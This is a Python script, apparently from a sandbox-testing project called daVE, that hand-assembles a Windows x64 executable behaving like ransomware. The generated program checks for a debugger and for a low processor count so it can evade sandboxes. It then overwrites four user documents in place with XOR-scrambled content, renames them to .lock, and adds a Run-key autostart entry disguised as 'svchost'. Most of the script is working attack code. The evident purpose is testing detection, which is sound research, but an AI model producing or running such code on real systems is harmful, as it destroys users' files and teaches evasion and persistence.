#!/usr/bin/env python3
"""
daVE · genera el PE32+ de ransomware del CRITERIO GLOBAL del goal.

QUE HACE

El ciclo de un cifrador de mercado, sobre los archivos que daVE sembro en el
almacen antes de arrancar la caja:

    para cada documento:
        NtCreateFile(FILE_OPEN)          abrir
        NtReadFile                       leer el contenido
        XOR 0x5A                         "cifrar"
        NtWriteFile(offset 0)            SOBREESCRIBIR EN EL SITIO
        NtSetInformationFile(Rename)     renombrar a .lock
        NtClose

y al final imprime cuantos proceso y termina.

El XOR no es criptografia y no pretende serlo: lo que importa para el criterio
—«el grafo detecta el patron automaticamente»— es la FORMA de los accesos, no
la fuerza del cifrado.  Un AES real produciria exactamente las mismas aristas.

Todo va por `syscall` crudo con los numeros del build 26100 sacados de un
ntdll real, y las estructuras (OBJECT_ATTRIBUTES, UNICODE_STRING,
FILE_RENAME_INFORMATION) con los offsets verificados contra las cabeceras de
Microsoft de este disco.

Uso:  tools/dave-make-ransom-pe.py <salida.exe>
"""
import struct, sys

IMAGE_BASE = 0x140000000
SEC_ALIGN, FILE_ALIGN = 0x1000, 0x200
TEXT_RVA, TEXT_RAW_OFF, SIZE_HDRS = 0x1000, 0x400, 0x400
TEXT_RAW_SIZE = 0xE00   # la persistencia agrego ~350 bytes y las rutas de NT completas ~450 mas
SIZE_IMAGE = 0x4000

SYS_CREATE_FILE = 0x37   # se completa abajo desde la tabla real
SYS = {}

# LAS RUTAS SON DE NT, COMPLETAS · `\??\C:\...`.  Un cifrador de verdad baja por la carpeta del usuario y abre por ruta de NT; el nombre a pelo
# (`doc0.txt`) que esta muestra usaba antes era un atajo que NT no acepta (OBJECT_PATH_SYNTAX_BAD) y que daVE toleraba, y esa tolerancia delataba la caja.
# Los documentos viven donde vive un documento: la carpeta Documents del USUARIO DE LA PERSONA Windows (persona/*.toml con
# os = "windows"), la misma que USERPROFILE y que el perfil del arbol.  Escrita a mano («user») se separo en cuanto la persona tuvo
# nombre: la caja sembraba los documentos en un perfil y la muestra los buscaba en otro.
def _persona_user():
    import glob, os, re
    here = os.path.dirname(os.path.abspath(__file__))
    for f in sorted(glob.glob(os.path.join(here, "..", "persona", "*.toml"))):
        kv = dict(re.findall(r'^(\w+)\s*=\s*"([^"]*)"', open(f, encoding="utf-8").read(), re.M))
        if kv.get("os") == "windows" and kv.get("user"):
            return kv["user"]
    return "user"
DOCS = "\\??\\C:\\Users\\" + _persona_user() + "\\Documents\\"
NAMES = [(DOCS + "doc0.txt", DOCS + "doc0.txt.lock"), (DOCS + "doc1.txt", DOCS + "doc1.txt.lock"),
         (DOCS + "doc2.txt", DOCS + "doc2.txt.lock"), (DOCS + "doc3.txt", DOCS + "doc3.txt.lock")]
MSG   = b"daVE/ransom: 4 documentos cifrados y renombrados\n"
MSG_NO = b"daVE/ransom: entorno sospechoso - no ejecuto el payload\n"

# Marco de pila (rsp tras el `sub`)
F_ARGS = 0x20          # argumentos 5..12 de las llamadas
F_OA   = 0x60          # OBJECT_ATTRIBUTES (48)
F_US   = 0x90          # UNICODE_STRING (16)
F_IOSB = 0xA0          # IO_STATUS_BLOCK (16)
F_FH   = 0xB0          # FileHandle
F_OFF  = 0xB8          # ByteOffset = 0
F_BUF  = 0xC0          # buffer de lectura (64)
F_REN  = 0x100         # FILE_RENAME_INFORMATION (20 + nombre)
F_PORT = 0x180         # ProcessDebugPort
F_SBI  = 0x190         # SYSTEM_BASIC_INFORMATION (64)
F_HKEY = 0x1E0         # handle de la clave Run
F_RUS  = 0x1E8         # UNICODE_STRING del nombre de valor (16)
F_ROA  = 0x200         # OBJECT_ATTRIBUTES de la clave (48)
FRAME  =  0x280   # el marco tiene que CUBRIR el campo mas alto · F_ROA+48 = 0x230

PROCESS_DEBUG_PORT       = 7
SYSTEM_BASIC_INFORMATION = 0
SBI_NPROC_OFF            = 56    # um/winternl.h:318 · 24 + 4*8

# LA PERSISTENCIA · la ruta va COMPLETA y absoluta.  Un cifrador real bajaria
# por RootDirectory desde `\Registry\Machine`; aqui se abre de una vez porque
# lo que esta muestra tiene que ejercitar es la ESCRITURA en la clave de
# arranque, no el recorrido.
RUNKEY = "\\registry\\machine\\software\\microsoft\\windows\\currentversion\\run"
RUNVAL = "svchost"
RUNDAT = "C:\\Users\\Public\\svchost.exe"
RUNKEY_BYTES = len(RUNKEY) * 2
RUNVAL_BYTES = len(RUNVAL) * 2
RUNDAT_BYTES = len(RUNDAT) * 2 + 2          # con el NUL · es un REG_SZ

# EL MARCO TIENE QUE CUBRIR TODOS LOS CAMPOS.
#
# Se comprueba aqui y no se deja a la vista: la primera version de la parte de
# registro puso F_ROA en 0x200 con FRAME en 0x200, o sea justo afuera, y el
# sintoma fue un VMFault escribiendo UNA PAGINA ARRIBA de la pila — que no
# dice de donde viene ni menciona el campo.
def _check_frame():
    campos = {"F_OA": (F_OA, 48), "F_US": (F_US, 16), "F_IOSB": (F_IOSB, 16),
              "F_FH": (F_FH, 8), "F_PORT": (F_PORT, 8), "F_SBI": (F_SBI, 64),
              "F_HKEY": (F_HKEY, 8), "F_RUS": (F_RUS, 16), "F_ROA": (F_ROA, 48)}
    for n, (off, size) in campos.items():
        if off + size > FRAME:
            raise SystemExit("%s termina en 0x%X y el marco es 0x%X" %
                             (n, off + size, FRAME))

def u32(v): return struct.pack("<I", v & 0xFFFFFFFF)
def u64(v): return struct.pack("<Q", v & 0xFFFFFFFFFFFFFFFF)
def i32(v): return struct.pack("<i", v)

class Asm:
    def __init__(self):
        self.c = bytearray(); self.fix = []; self.lbl = {}
    def e(self, b): self.c.extend(b)
    def L(self, n): self.lbl[n] = len(self.c)
    def rel(self, op, n, label):
        self.fix.append((len(self.c), n, label)); self.e(op + i32(0))
    def resolve(self):
        for at, n, name in self.fix:
            self.c[at+n-4:at+n] = i32(self.lbl[name] - (at + n))
        return bytes(self.c)

def disp32(base_reg_sib, off):
    """[rsp+off] con disp32 · rsp SIEMPRE necesita SIB (0x24)."""
    return bytes([base_reg_sib]) + u32(off)

def mov_rsp_imm64(a, off, val):
    """mov qword [rsp+off], imm32 (extendido con signo) · val chico."""
    a.e(b"\x48\xC7\x84\x24" + u32(off) + u32(val))

def lea_rsp(a, reg_bits, off):
    """lea REG, [rsp+off] · reg_bits: 0=rax 1=rcx 2=rdx 6=rsi 7=rdi, r8=+REX.R"""
    rex = 0x48 | (0x04 if reg_bits >= 8 else 0)
    a.e(bytes([rex, 0x8D, 0x84 | ((reg_bits & 7) << 3), 0x24]) + u32(off))

def mov_rsp_reg(a, off, reg_bits):
    """mov [rsp+off], REG"""
    rex = 0x48 | (0x04 if reg_bits >= 8 else 0)
    a.e(bytes([rex, 0x89, 0x84 | ((reg_bits & 7) << 3), 0x24]) + u32(off))

def mov_reg_rsp(a, reg_bits, off):
    """mov REG, [rsp+off]"""
    rex = 0x48 | (0x04 if reg_bits >= 8 else 0)
    a.e(bytes([rex, 0x8B, 0x84 | ((reg_bits & 7) << 3), 0x24]) + u32(off))

def syscall_n(a, n):
    a.e(b"\xB8" + u32(n))
    a.rel(b"\xE8", 5, "stub")

def build(sysnos):
    _check_frame()
    a = Asm()
    # rcx = handle de consola · se guarda en rbx (callee-saved, el stub no lo toca)
    a.e(b"\x48\x81\xEC" + u32(FRAME))          # sub rsp, FRAME
    a.e(b"\x48\x89\xCB")                        # mov rbx,rcx
    a.e(b"\x45\x31\xE4")                        # xor r12d,r12d   · indice
    # r14 = DESPLAZAMIENTO EN BYTES dentro de la tabla, no el indice.
    #
    # El SIB de x86 solo escala por 1, 2, 4 u 8 · no hay *32.  La primera
    # version usaba `[r13+r12*8]` creyendo que indexaba entradas de 32 bytes:
    # leia el puntero de la entrada 0 para i=0, y despues los CAMPOS de la
    # entrada 0 como si fueran entradas.  No habria fallado en el primer
    # documento, que es lo peor: habria "funcionado" una vuelta.
    a.e(b"\x4D\x31\xF6")                        # xor r14,r14
    a.e(b"\x49\xBD" + u64(0))                   # movabs r13, TABLA (se parchea)
    tabla_at = len(a.c) - 8

    # ── PRIMERO, EL RECONOCIMIENTO ───────────────────────────────────────
    # Un cifrador de mercado no empieza cifrando: primero mira donde cayo.
    # Si huele a sandbox, se va sin tocar nada — y entonces no hay nada que
    # analizar.  Eso es lo que la politica de deception tiene que desviar.
    #
    # NtQueryInformationProcess(-1, ProcessDebugPort, &port, 8, NULL)
    mov_rsp_imm64(a, F_PORT, 0)
    mov_rsp_imm64(a, 0x20, 0)
    a.e(b"\x48\xC7\xC1\xFF\xFF\xFF\xFF")                # mov rcx,-1
    a.e(b"\x48\xC7\xC2" + u32(PROCESS_DEBUG_PORT))       # mov rdx,7
    lea_rsp(a, 8, F_PORT)                                  # r8 = &port
    a.e(b"\x41\xB9" + u32(8))                             # mov r9d,8
    syscall_n(a, sysnos["NtQueryInformationProcess"])

    # NtQuerySystemInformation(SystemBasicInformation, &sbi, 64, NULL)
    a.e(b"\x48\xC7\xC1" + u32(SYSTEM_BASIC_INFORMATION))  # mov rcx,0
    lea_rsp(a, 2, F_SBI)                                   # rdx = &sbi
    a.e(b"\x41\xB8" + u32(64))                            # mov r8d,64
    a.e(b"\x45\x31\xC9")                                  # xor r9d,r9d
    syscall_n(a, sysnos["NtQuerySystemInformation"])

    a.e(b"\x48\x83\xBC\x24" + u32(F_PORT) + b"\x00")     # cmpq [rsp+F_PORT],0
    a.rel(b"\x0F\x85", 6, "aborta")                        # jne aborta
    a.e(b"\x0F\xB6\x84\x24" + u32(F_SBI + SBI_NPROC_OFF)) # movzbl nproc,eax
    a.e(b"\x83\xF8\x02")                                  # cmp eax,2
    a.rel(b"\x0F\x8C", 6, "aborta")                        # jl aborta

    a.L("loop")
    # rsi = nombre, r15 = largo en bytes  ·  [r13 + r14]
    a.e(b"\x4B\x8B\x74\x35\x00")                # mov rsi,[r13+r14+0]   nombre
    a.e(b"\x4F\x8B\x7C\x35\x08")                # mov r15,[r13+r14+8]   largo

    # UNICODE_STRING en rsp+F_US · Length y MaximumLength en BYTES
    a.e(b"\x66\x44\x89\xBC\x24" + u32(F_US))        # mov [rsp+F_US], r15w
    a.e(b"\x66\x44\x89\xBC\x24" + u32(F_US + 2))    # mov [rsp+F_US+2], r15w
    mov_rsp_reg(a, F_US + 8, 6)                     # mov [rsp+F_US+8], rsi

    # OBJECT_ATTRIBUTES en rsp+F_OA · Length(4)=48, ObjectName(8)@+16
    for k in range(0, 48, 8):
        mov_rsp_imm64(a, F_OA + k, 0)
    a.e(b"\xC7\x84\x24" + u32(F_OA) + u32(48))      # mov dword [rsp+F_OA],48
    lea_rsp(a, 0, F_US)                             # lea rax,[rsp+F_US]
    mov_rsp_reg(a, F_OA + 16, 0)                    # mov [rsp+F_OA+16],rax

    # NtCreateFile(&FH, ALL, &OA, &IOSB, 0,0,0, FILE_OPEN, 0,0,0)
    lea_rsp(a, 1, F_FH)                             # rcx = &FileHandle
    a.e(b"\x48\xC7\xC2" + u32(0x001F01FF))          # rdx = acceso amplio
    lea_rsp(a, 8, F_OA)                             # r8  = &OA
    lea_rsp(a, 9, F_IOSB)                           # r9  = &IOSB
    for k, v in ((0x20,0),(0x28,0),(0x30,0),(0x38,1),(0x40,0),(0x48,0),(0x50,0)):
        mov_rsp_imm64(a, k, v)
    syscall_n(a, sysnos["NtCreateFile"])
    a.e(b"\x85\xC0")                                # test eax,eax
    a.rel(b"\x0F\x85", 6, "siguiente")              # jnz siguiente

    # El handle del archivo va en rbp, NO en r14.
    #
    # r14 pasó a llevar el desplazamiento en la tabla al arreglar el SIB, y la
    # version anterior lo pisaba aqui con el handle: la primera vuelta
    # funcionaba y la segunda leia la tabla desde una direccion que era un
    # HANDLE.  Otra vez el mismo defecto — un registro con dos significados.
    a.e(b"\x48\x8B\xAC\x24" + u32(F_FH))            # mov rbp,[rsp+F_FH]
    mov_rsp_imm64(a, F_OFF, 0)                      # ByteOffset = 0

    # NtReadFile(r14,0,0,0,&IOSB,&BUF,64,&OFF,0)
    a.e(b"\x48\x89\xE9")                            # mov rcx,rbp  (handle)
    a.e(b"\x31\xD2\x45\x31\xC0\x45\x31\xC9")        # xor edx / r8d / r9d
    lea_rsp(a, 0, F_IOSB); mov_rsp_reg(a, 0x20, 0)
    lea_rsp(a, 0, F_BUF);  mov_rsp_reg(a, 0x28, 0)
    mov_rsp_imm64(a, 0x30, 64)
    lea_rsp(a, 0, F_OFF);  mov_rsp_reg(a, 0x38, 0)
    mov_rsp_imm64(a, 0x40, 0)
    syscall_n(a, sysnos["NtReadFile"])

    # rcx = IOSB.Information (bytes leidos) · "cifrar" con XOR 0x5A
    mov_reg_rsp(a, 1, F_IOSB + 8)                   # mov rcx,[rsp+IOSB+8]
    a.e(b"\x48\x85\xC9")                            # test rcx,rcx
    a.rel(b"\x0F\x84", 6, "siguiente")              # jz siguiente
    a.e(b"\x31\xC0")                                # xor eax,eax
    a.L("xor")
    a.e(b"\x80\xB4\x04" + u32(F_BUF) + b"\x5A")     # xorb $0x5A,[rsp+rax+F_BUF]
    a.e(b"\x48\xFF\xC0")                            # inc rax
    a.e(b"\x48\x39\xC8")                            # cmp rax,rcx
    a.rel(b"\x0F\x82", 6, "xor")                    # jb xor

    # NtWriteFile(r14,0,0,0,&IOSB,&BUF,len,&OFF,0) · SOBREESCRIBE EN EL SITIO
    mov_rsp_reg(a, 0x30, 1)                         # mov [rsp+0x30],rcx (len)
    a.e(b"\x48\x89\xE9")                            # mov rcx,rbp  (handle)
    a.e(b"\x31\xD2\x45\x31\xC0\x45\x31\xC9")
    lea_rsp(a, 0, F_IOSB); mov_rsp_reg(a, 0x20, 0)
    lea_rsp(a, 0, F_BUF);  mov_rsp_reg(a, 0x28, 0)
    mov_rsp_imm64(a, F_OFF, 0)
    lea_rsp(a, 0, F_OFF);  mov_rsp_reg(a, 0x38, 0)
    mov_rsp_imm64(a, 0x40, 0)
    syscall_n(a, sysnos["NtWriteFile"])

    # FILE_RENAME_INFORMATION en rsp+F_REN · nombre nuevo desde la tabla
    a.e(b"\x4B\x8B\x74\x35\x10")                    # mov rsi,[r13+r14+16]
    a.e(b"\x4F\x8B\x7C\x35\x18")                    # mov r15,[r13+r14+24]
    mov_rsp_imm64(a, F_REN, 0)
    mov_rsp_imm64(a, F_REN + 8, 0)
    a.e(b"\x44\x89\xBC\x24" + u32(F_REN + 16))      # mov [rsp+F_REN+16],r15d
    lea_rsp(a, 7, F_REN + 20)                       # lea rdi,[rsp+F_REN+20]
    a.e(b"\x4C\x89\xF9")                            # mov rcx,r15  (bytes)
    a.e(b"\xF3\xA4")                                # rep movsb

    # NtSetInformationFile(r14,&IOSB,&REN,20+len,FileRenameInformation=10)
    a.e(b"\x48\x89\xE9")                            # mov rcx,rbp  (handle)
    lea_rsp(a, 2, F_IOSB)                           # rdx = &IOSB
    lea_rsp(a, 8, F_REN)                            # r8  = &REN
    a.e(b"\x49\x8D\x4F\x14")                        # lea rcx,[r15+20]  (ojo: rcx)
    a.e(b"\x49\x89\xC9")                            # mov r9,rcx        (largo)
    a.e(b"\x48\x89\xE9")                            # mov rcx,rbp  (handle)  (restaurar rcx)
    mov_rsp_imm64(a, 0x20, 10)                      # FileRenameInformation
    syscall_n(a, sysnos["NtSetInformationFile"])

    # NtClose(r14)
    a.e(b"\x48\x89\xE9")
    syscall_n(a, sysnos["NtClose"])

    a.L("siguiente")
    a.e(b"\x49\xFF\xC4")                            # inc r12
    a.e(b"\x49\x83\xC6\x20")                        # add r14,32
    a.e(b"\x49\x83\xFC\x04")                        # cmp r12,4
    a.rel(b"\x0F\x8C", 6, "loop")                   # jl loop

    # ── Y AHORA LA PERSISTENCIA ──────────────────────────────────────────
    #
    # Cifrar es el ruido; volver despues del reinicio es el negocio.  Una
    # muestra que cifra y NO persiste es media muestra, y un sandbox que solo
    # mira el disco ve la mitad del acto.
    #
    # NtOpenKey(&hkey, KEY_ALL, &OA)  sobre
    # \registry\machine\software\microsoft\windows\currentversion\run
    a.e(b"\x48\xBE" + u64(0)); rkey_at = len(a.c) - 8   # movabs rsi, RUTA
    a.e(b"\x41\xBF" + u32(RUNKEY_BYTES))                # mov r15d, largo

    a.e(b"\x66\x44\x89\xBC\x24" + u32(F_US))          # US.Length    = r15w
    a.e(b"\x66\x44\x89\xBC\x24" + u32(F_US + 2))      # US.MaxLength = r15w
    mov_rsp_reg(a, F_US + 8, 6)                            # US.Buffer    = rsi
    for k in range(0, 48, 8):
        mov_rsp_imm64(a, F_ROA + k, 0)
    a.e(b"\xC7\x84\x24" + u32(F_ROA) + u32(48))         # OA.Length = 48
    lea_rsp(a, 0, F_US)
    mov_rsp_reg(a, F_ROA + 16, 0)                          # OA.ObjectName

    lea_rsp(a, 1, F_HKEY)                                  # rcx = &hkey
    a.e(b"\x48\xC7\xC2" + u32(0x000F003F))              # rdx = KEY_ALL_ACCESS
    lea_rsp(a, 8, F_ROA)                                   # r8  = &OA
    syscall_n(a, sysnos["NtOpenKey"])
    a.e(b"\x85\xC0")                                     # test eax,eax
    a.rel(b"\x0F\x85", 6, "sin_persistencia")            # jnz …

    # NtSetValueKey(hkey, &ValueName, 0, REG_SZ, Data, Size)
    # Los argumentos 5 y 6 van en la pila, en [rsp+0x20] y [rsp+0x28] · el ABI
    # de NT reserva los cuatro huecos de registro igual, asi que el quinto
    # empieza en +0x20 y no en +0x00.
    a.e(b"\x48\xBE" + u64(0)); rval_at = len(a.c) - 8   # movabs rsi, NOMBRE
    a.e(b"\x41\xBF" + u32(RUNVAL_BYTES))
    a.e(b"\x66\x44\x89\xBC\x24" + u32(F_RUS))
    a.e(b"\x66\x44\x89\xBC\x24" + u32(F_RUS + 2))
    mov_rsp_reg(a, F_RUS + 8, 6)

    a.e(b"\x48\xBE" + u64(0)); rdat_at = len(a.c) - 8   # movabs rsi, DATO
    mov_rsp_reg(a, 0x20, 6)                                # arg5 = Data
    mov_rsp_imm64(a, 0x28, RUNDAT_BYTES)                   # arg6 = Size

    mov_reg_rsp(a, 1, F_HKEY)                              # rcx = hkey
    lea_rsp(a, 2, F_RUS)                                   # rdx = &ValueName
    a.e(b"\x45\x31\xC0")                                # xor r8d,r8d  (TitleIndex)
    a.e(b"\x41\xB9" + u32(1))                            # r9d = REG_SZ
    syscall_n(a, sysnos["NtSetValueKey"])

    mov_reg_rsp(a, 1, F_HKEY)
    syscall_n(a, sysnos["NtClose"])

    a.L("sin_persistencia")

    # --- informe por consola ---
    a.e(b"\x48\xBE" + u64(0)); msg_at = len(a.c) - 8   # movabs rsi, MSG
    a.e(b"\xBA" + u32(len(MSG)))                        # mov edx,len
    a.rel(b"\xE9", 5, "emitir")

    a.L("aborta")
    a.e(b"\x48\xBE" + u64(0)); msgno_at = len(a.c) - 8 # movabs rsi, MSG_NO
    a.e(b"\xBA" + u32(len(MSG_NO)))

    a.L("emitir")
    mov_rsp_reg(a, 0x30, 2)                             # largo -> arg7
    lea_rsp(a, 0, F_IOSB); mov_rsp_reg(a, 0x20, 0)
    mov_rsp_reg(a, 0x28, 6)
    mov_rsp_imm64(a, 0x38, 0)
    mov_rsp_imm64(a, 0x40, 0)
    a.e(b"\x48\x89\xD9")                            # mov rcx,rbx
    a.e(b"\x31\xD2\x45\x31\xC0\x45\x31\xC9")
    syscall_n(a, sysnos["NtWriteFile"])

    a.e(b"\x48\x31\xC9\x48\x31\xD2")                # xor rcx,rcx / rdx,rdx
    syscall_n(a, sysnos["NtTerminateProcess"])
    a.e(b"\xEB\xFE")

    a.L("stub")
    a.e(b"\x4C\x8B\xD1\x0F\x05\xC3")                # mov r10,rcx · syscall · ret

    # --- datos ---
    while len(a.c) % 8: a.e(b"\x90")
    a.L("tabla")
    tabla_off = len(a.c)
    a.e(b"\x00" * (32 * len(NAMES)))
    while len(a.c) % 8: a.e(b"\x00")
    name_offs = []
    for old, new in NAMES:
        o1 = len(a.c); a.e(old.encode("utf-16-le"))
        while len(a.c) % 8: a.e(b"\x00")
        o2 = len(a.c); a.e(new.encode("utf-16-le"))
        while len(a.c) % 8: a.e(b"\x00")
        name_offs.append((o1, len(old) * 2, o2, len(new) * 2))
    runkey_off = len(a.c); a.e(RUNKEY.encode("utf-16-le"))
    while len(a.c) % 8: a.e(b"\x00")
    runval_off = len(a.c); a.e(RUNVAL.encode("utf-16-le"))
    while len(a.c) % 8: a.e(b"\x00")
    rundat_off = len(a.c); a.e(RUNDAT.encode("utf-16-le") + b"\x00\x00")
    while len(a.c) % 8: a.e(b"\x00")
    msg_off = len(a.c); a.e(MSG)
    while len(a.c) % 8: a.e(b"\x00")
    msgno_off = len(a.c); a.e(MSG_NO)

    code = bytearray(a.resolve())
    va = IMAGE_BASE + TEXT_RVA
    # La tabla, con direcciones ABSOLUTAS · el PE no tiene .reloc y se carga en
    # su ImageBase, asi que un puntero absoluto es correcto y ahorra el baile
    # de rip-relative para datos indexados.
    for i, (o1, l1, o2, l2) in enumerate(name_offs):
        b = tabla_off + i * 32
        code[b+0:b+8]   = u64(va + o1)
        code[b+8:b+16]  = u64(l1)
        code[b+16:b+24] = u64(va + o2)
        code[b+24:b+32] = u64(l2)
    code[tabla_at:tabla_at+8] = u64(va + tabla_off)
    code[msg_at:msg_at+8] = u64(va + msg_off)
    code[msgno_at:msgno_at+8] = u64(va + msgno_off)
    code[rkey_at:rkey_at+8] = u64(va + runkey_off)
    code[rval_at:rval_at+8] = u64(va + runval_off)
    code[rdat_at:rdat_at+8] = u64(va + rundat_off)
    return bytes(code)

def main():
    if len(sys.argv) < 2:
        print(__doc__); return 2
    # Los numeros salen de la tabla generada del ntdll real · no se escriben aqui.
    import re, os
    src = os.path.join(os.path.dirname(__file__), "..", "dave", "nt_syscalls_26100.c")
    tbl = dict((m.group(2), int(m.group(1)))
               for m in re.finditer(r'\{\s*(\d+),\s*"(\w+)"\s*\}', open(src).read()))
    need = ["NtCreateFile","NtReadFile","NtWriteFile","NtSetInformationFile",
            "NtClose","NtTerminateProcess","NtQueryInformationProcess",
            "NtQuerySystemInformation","NtOpenKey","NtSetValueKey"]
    for n in need:
        if n not in tbl: print("falta %s en la tabla de syscalls" % n); return 1
    code = build(tbl)
    if len(code) > TEXT_RAW_SIZE:
        print("el codigo no entra (%d > %d)" % (len(code), TEXT_RAW_SIZE)); return 1

    hdr = bytearray(SIZE_HDRS)
    hdr[0:2] = b"MZ"; struct.pack_into("<I", hdr, 0x3C, 0x80)
    pe = 0x80; hdr[pe:pe+4] = b"PE\0\0"
    struct.pack_into("<H", hdr, pe+4, 0x8664)
    struct.pack_into("<H", hdr, pe+6, 1)
    struct.pack_into("<H", hdr, pe+20, 240)
    struct.pack_into("<H", hdr, pe+22, 0x0022)
    opt = pe + 24
    struct.pack_into("<H", hdr, opt,     0x020B)
    struct.pack_into("<I", hdr, opt+16,  TEXT_RVA)
    struct.pack_into("<Q", hdr, opt+24,  IMAGE_BASE)
    struct.pack_into("<I", hdr, opt+32,  SEC_ALIGN)
    struct.pack_into("<I", hdr, opt+36,  FILE_ALIGN)
    struct.pack_into("<H", hdr, opt+40,  6)
    struct.pack_into("<I", hdr, opt+56,  SIZE_IMAGE)
    struct.pack_into("<I", hdr, opt+60,  SIZE_HDRS)
    struct.pack_into("<H", hdr, opt+68,  3)
    struct.pack_into("<I", hdr, opt+108, 16)
    sec = opt + 240
    hdr[sec:sec+8] = b".text\0\0\0"
    struct.pack_into("<I", hdr, sec+8,  len(code))
    struct.pack_into("<I", hdr, sec+12, TEXT_RVA)
    struct.pack_into("<I", hdr, sec+16, TEXT_RAW_SIZE)
    struct.pack_into("<I", hdr, sec+20, TEXT_RAW_OFF)
    struct.pack_into("<I", hdr, sec+36, 0x60000020)

    body = bytearray(TEXT_RAW_SIZE)
    body[0:len(code)] = code
    with open(sys.argv[1], "wb") as f:
        f.write(bytes(hdr) + bytes(body))
    print("%s · %d bytes · %d documentos · syscalls del build 26100"
          % (sys.argv[1], len(code), len(NAMES)))
    return 0

if __name__ == "__main__":
    sys.exit(main())
